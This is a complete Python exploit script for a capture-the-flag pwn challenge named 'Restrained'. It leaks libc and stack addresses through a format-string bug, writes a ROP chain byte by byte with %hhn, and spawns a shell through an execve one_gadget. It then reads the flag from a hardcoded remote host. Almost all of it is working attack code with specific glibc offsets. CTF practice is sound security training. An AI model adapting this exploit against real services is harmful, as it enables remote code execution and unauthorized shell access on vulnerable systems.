#!/usr/bin/env python3
"""
Restrained - Snyk FTF 2026 (PWN, Medium)
Format string → leak addresses → byte-by-byte ROP write → execve shell

Binary: 16 rounds of read(0, buf, 24) + printf(buf)
Strategy: Round 0 leaks, Rounds 1-N write ROP chain, remaining rounds = dummy
"""
from pwn import *
import sys, re, time

HOST, PORT = "143.198.242.59", 44316
LOCAL_HOST, LOCAL_PORT = "127.0.0.1", 10002

# Offsets for glibc 2.42 (Ubuntu 25.10) — found with objdump / one_gadget / ropper
LIBC_RET_OFF = 0x2a575   # __libc_start_main return (where main returns into libc)
POP_R15_RET  = 0x11b8b9  # pop r15; ret
EXECVE_OG    = 0xf8d09   # execve("/bin/sh") one_gadget

context.arch = 'amd64'
context.log_level = 'info'


def write_byte(p, val, addr):
    """Write a single byte using %hhn. Format string (16B) + address (8B) = 24B."""
    if val == 0:
        fmt = b"%10$hhn"
    else:
        fmt = f"%{val}c%10$hhn".encode()
    payload = fmt.ljust(16, b'\x00') + p64(addr)
    try: p.recv(4096, timeout=2)
    except: pass
    p.send(payload)
    time.sleep(0.15)


def solve(target):
    p = remote(LOCAL_HOST, LOCAL_PORT) if target == 'local' else remote(HOST, PORT)

    # === Round 0: Leak everything we need in one shot ===
    # %17$ = main's return addr (libc)    %12$ = saved RBP
    # %18$ = value at target+8            %19$ = value at target+16
    p.recv(4096, timeout=3)
    p.send(b"%17$p.%12$p.%18$p.%19$p\x00")
    time.sleep(0.3)
    resp = p.recv(4096, timeout=3).decode(errors='replace')
    if ': ' in resp: resp = resp.split(': ', 1)[1]
    parts = resp.strip().split('\n')[0].split('.')

    parse = lambda s: 0 if s.strip() in ('(nil)', '0x0') else int(s.strip(), 16)
    libc_ret, saved_rbp, cur8, cur16 = [parse(p) for p in parts[:4]]

    libc_base = libc_ret - LIBC_RET_OFF
    target_addr = saved_rbp + 8   # main's return address on stack

    if libc_base & 0xfff != 0:
        log.error(f"Bad libc base: {hex(libc_base)}")
        p.close(); return None

    pop_r15  = libc_base + POP_R15_RET
    execve   = libc_base + EXECVE_OG

    log.success(f"Libc base: {hex(libc_base)}")
    log.success(f"Target:    {hex(target_addr)}")

    # === Compute byte writes: only write bytes that differ from current values ===
    #
    # ROP chain at target_addr:
    #   +0:  pop r15; ret    (partial overwrite of existing libc_ret)
    #   +8:  0x0             (popped into r15 → satisfies one_gadget constraint)
    #   +16: execve_og       (ret lands here → shell)

    writes = []
    # Slot 0: overwrite libc_ret → pop_r15; ret (only changed bytes)
    for i in range(6):
        if p64(libc_ret)[i] != p64(pop_r15)[i]:
            writes.append((target_addr + i, p64(pop_r15)[i]))
    # Slot 1: zero out target+8 (only non-zero bytes)
    for i in range(6):
        if p64(cur8)[i] != 0:
            writes.append((target_addr + 8 + i, 0))
    # Slot 2: write execve one_gadget to target+16 (only changed bytes)
    for i in range(6):
        if p64(cur16)[i] != p64(execve)[i]:
            writes.append((target_addr + 16 + i, p64(execve)[i]))

    total = len(writes)
    log.info(f"Writes needed: {total}/15")
    if total > 15:
        log.error("Too many writes (bad ASLR roll), retry")
        p.close(); return None

    # === Rounds 1-N: write one byte per round ===
    for i, (addr, val) in enumerate(writes):
        write_byte(p, val, addr)
        log.info(f"  Write {i+1}/{total}: 0x{val:02x} -> {hex(addr)}")

    # === Remaining rounds: harmless dummy data ===
    for _ in range(16 - 1 - total):
        try: p.recv(4096, timeout=2)
        except: pass
        p.send(b"A\x00" + b"\x00" * 22)
        time.sleep(0.05)

    # === vuln() returns → main() returns → hits our ROP chain → shell! ===
    time.sleep(0.5)
    try: p.recv(4096, timeout=1)
    except: pass
    try:
        p.sendline(b"id")
        out = p.recv(4096, timeout=3).decode(errors='replace')
        if 'uid=' in out:
            log.success("SHELL!")
            p.sendline(b"cat /home/ctf/flag.txt 2>/dev/null || cat flag.txt")
            time.sleep(0.5)
            out += p.recv(4096, timeout=3).decode(errors='replace')
        flags = re.findall(r'flag\{[^}]+\}', out)
        if flags:
            log.success(f"FLAG: {flags[0]}")
            p.close(); return flags[0]
    except EOFError:
        log.warning("No shell (EOF)")
    p.close(); return None


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else 'local'
    for attempt in range(5):
        log.info(f"--- Attempt {attempt+1}/5 ---")
        flag = solve(mode)
        if flag:
            log.success(f"SOLVED on attempt {attempt+1}!")
            break
        log.warning("Failed, retrying (ASLR reroll)...")
    else:
        log.error("All attempts failed")
